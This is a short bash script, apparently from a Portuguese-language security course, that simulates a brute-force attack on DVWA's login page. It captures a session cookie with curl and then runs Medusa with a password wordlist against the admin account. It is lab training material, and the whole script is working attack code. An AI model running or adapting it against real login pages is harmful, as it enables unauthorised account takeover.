#!/bin/bash
# dvwa_bruteforce.sh
# Simulação de ataque de força bruta ao formulário de login do DVWA
# Pré-requisito: DVWA com nível de segurança "low" (sem token CSRF dinâmico)
# Uso: ./dvwa_bruteforce.sh <IP_DO_ALVO>

if [ -z "$1" ]; then
  echo "Uso: $0 <IP_DO_ALVO>"
  exit 1
fi

TARGET_IP="$1"
PASSWORDS="../wordlists/senhas.txt"

echo "[*] Capturando cookie de sessão (PHPSESSID) do DVWA..."
PHPSESSID=$(curl -s -c - "http://$TARGET_IP/dvwa/login.php" | grep PHPSESSID | awk '{print $7}')

if [ -z "$PHPSESSID" ]; then
  echo "[!] Não foi possível capturar o PHPSESSID. Verifique se o DVWA está acessível."
  exit 1
fi

echo "[*] Cookie capturado: $PHPSESSID"
echo "[*] Iniciando ataque de força bruta via Medusa (módulo web-form)..."

medusa -h "$TARGET_IP" -u admin -P "$PASSWORDS" \
  -M web-form \
  -m FORM:"/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed" \
  -m COOKIE:"security=low; PHPSESSID=$PHPSESSID"

echo "[*] Ataque finalizado. Verifique a saída acima por linhas marcadas como [SUCCESS]."
echo "[*] Observação: em níveis de segurança 'medium' ou 'high', o DVWA passa a exigir"
echo "    um token anti-CSRF renovado a cada tentativa, o que é uma limitação conhecida"
echo "    do módulo web-form do Medusa (ver 'Aula Extra: Limitações do Medusa')."
